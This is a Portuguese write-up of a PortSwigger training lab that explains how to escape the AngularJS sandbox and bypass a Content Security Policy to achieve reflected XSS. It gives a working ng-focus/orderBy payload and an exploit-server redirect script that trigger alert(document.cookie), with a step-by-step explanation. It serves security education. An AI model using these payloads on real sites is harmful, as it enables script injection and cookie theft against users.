# Lab 28 — Reflected XSS with AngularJS sandbox escape and CSP

**Nível:** Expert  
**URL:** https://portswigger.net/web-security/cross-site-scripting/contexts/client-side-template-injection/lab-angular-sandbox-escape-and-csp  
**Categoria:** XSS

## Objetivo
Escapar o sandbox AngularJS, bypassar a CSP e executar `alert(document.cookie)`.

## Vulnerabilidade
A aplicação usa AngularJS com sandbox E tem CSP habilitada. A CSP bloqueia scripts inline e externos. Porém, o AngularJS processa diretivas `ng-*` como parte do seu framework (já carregado da origem permitida). O objeto `$event` do AngularJS expõe `composedPath()` que retorna um array terminando sempre em `window`, e o filtro `orderBy` avalia expressões ao iterar — quando alcança `window`, a expressão é avaliada no escopo global.

## Passos para resolver
1. Confirme que CSP bloqueia scripts inline
2. Identifique que o AngularJS está carregado (origem permitida pela CSP)
3. Construa o payload usando `ng-focus` e `$event.composedPath()|orderBy`
4. Use `#x` no fragmento para acionar `onfocus` automaticamente
5. Entregue via exploit server

## Payload
```
<input id=x ng-focus=$event.composedPath()|orderBy:'(z=alert)(document.cookie)'>#x
```

**Payload para o exploit server:**
```html
<script>
location='https://[LAB-ID].web-security-academy.net/?search=<input id=x ng-focus=$event.composedPath()|orderBy:\'(z=alert)(document.cookie)\'>#x';
</script>
```

## Por que funciona
1. `<input id=x>` cria um elemento focalizável com id "x"
2. `ng-focus=...` adiciona handler AngularJS para o evento focus
3. `#x` no final da URL faz o navegador focar automaticamente no elemento com id "x"
4. Quando focado, AngularJS avalia: `$event.composedPath()|orderBy:'(z=alert)(document.cookie)'`
5. `$event.composedPath()` retorna array de elementos do evento, terminando com `window`
6. O filtro `orderBy` itera o array avaliando `(z=alert)(document.cookie)` para cada elemento
7. Quando chega em `window`, `z=alert` é executado no escopo de `window`, e `z(document.cookie)` chama `alert(document.cookie)`
8. O CSP não bloqueia porque o AngularJS já está carregado da origem permitida e processa diretivas `ng-*` internamente

Funciona apenas no Chrome (dependência de `composedPath()`).
